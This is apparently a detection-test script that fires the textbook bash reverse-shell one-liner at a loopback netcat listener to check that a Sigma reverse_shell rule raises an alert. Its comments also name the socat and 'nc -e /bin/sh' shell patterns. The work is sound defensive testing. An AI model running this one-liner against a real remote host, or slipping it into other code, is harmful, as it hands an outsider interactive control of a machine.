#!/usr/bin/env bash
# REVERSE-SHELL validation scenario: the textbook bash reverse shell.
#
# A listener on 127.0.0.1 plays the operator's side: it accepts one connection, sends `id` and
# `exit` down it, and keeps what comes back. The "victim" side is the classic one-liner,
#   bash -c 'bash -i >& /dev/tcp/127.0.0.1/PORT 0>&1'
# which wires an interactive bash to a TCP connection through bash's own /dev/tcp. Both ends are
# on the loopback interface (127.0.0.1), so nothing outside the host can reach the shell or be
# reached by it, and the listener is torn down as soon as the one test connection ends.
#
# What it exercises: the Sigma rule reverse_shell (rules/sigma/linux/reverse_shell.yml), which
# keys on `/dev/tcp/` in a command line. The rule's other two patterns, `socat exec` and
# `nc -e /bin/sh` (the Debian nc.traditional), are not run: they need a tool that is not on
# every distribution.
#
# Safety: loopback only; the shell answers `id` and `exit`, nothing else; the wait for it is
# capped at 15 s and the shell is killed at exit if it is still there.
#
# Usage:
#   1) terminal A: sudo target/release/agent run
#   2) terminal B: ./scenarios/linux/reverse-shell.sh
#   3) expected in terminal A: the reverse shell alert (see the sidecar)

set -euo pipefail

. "$(dirname "${BASH_SOURCE[0]}")/../../lib/common.sh"

require_command nc
require_command bash
require_command setsid

PORT=4446

make_workdir WORK "${TMPDIR:-/tmp}" synthaea-scenario-revshell-
REPLY_FILE="$WORK/reply"

# The operator's side. The input of nc stays open for 2 s after `exit`: Ncat (the only `nc` on
# RHEL, Rocky and Fedora) ends the connection the moment its input ends, and the OpenBSD `nc`
# waits for the reply on its own, so the pause costs it 2 s.
# shellcheck disable=SC2016  # $1... are the inner bash's positional parameters
start_loopback_listener '
  port=$1 out=$2
  { printf "id\nexit\n"; sleep 2; } | { nc -l -s 127.0.0.1 -p "$port" 2>/dev/null || nc -l 127.0.0.1 "$port"; } >"$out"
' "$PORT" "$REPLY_FILE"

sleep 1
say "Operator listening on 127.0.0.1:$PORT; starting the reverse shell..."

# The victim's side: the one-liner, as an attacker would paste it. It runs in the background so
# the wait below is bounded. `setsid` detaches it from the terminal: an interactive bash that
# has one (the rig's ssh session gives the scenario a pty) tries to take it over from a
# background process group, and the system stops it there for good, the scenario with it.
# `timeout` is not used for the same reason.
setsid bash -c "bash -i >& /dev/tcp/127.0.0.1/$PORT 0>&1" 2>/dev/null &
VICTIM=$!
add_cleanup kill_process "$VICTIM"
for _ in $(seq 1 15); do
    kill -0 "$VICTIM" 2>/dev/null || break
    sleep 1
done
# Only reap a shell that is gone: `wait` on one still running would block for good.
if kill -0 "$VICTIM" 2>/dev/null; then
    say "  the shell is still open after 15 s; it is stopped at exit"
else
    wait "$VICTIM" 2>/dev/null || true
fi

sleep 1
if ! grep -q 'uid=' "$REPLY_FILE" 2>/dev/null; then
    # Fail loudly: a scenario that "succeeds" without a shell behind the connection validates
    # nothing.
    echo "FAIL: the reverse shell never answered on 127.0.0.1:$PORT (reply: $(cat "$REPLY_FILE" 2>/dev/null || true))" >&2
    exit 1
fi
say "  the operator got the shell's answer: $(grep -o 'uid=[^ ]*' "$REPLY_FILE" | head -1)"

done_msg "the reverse shell alert"
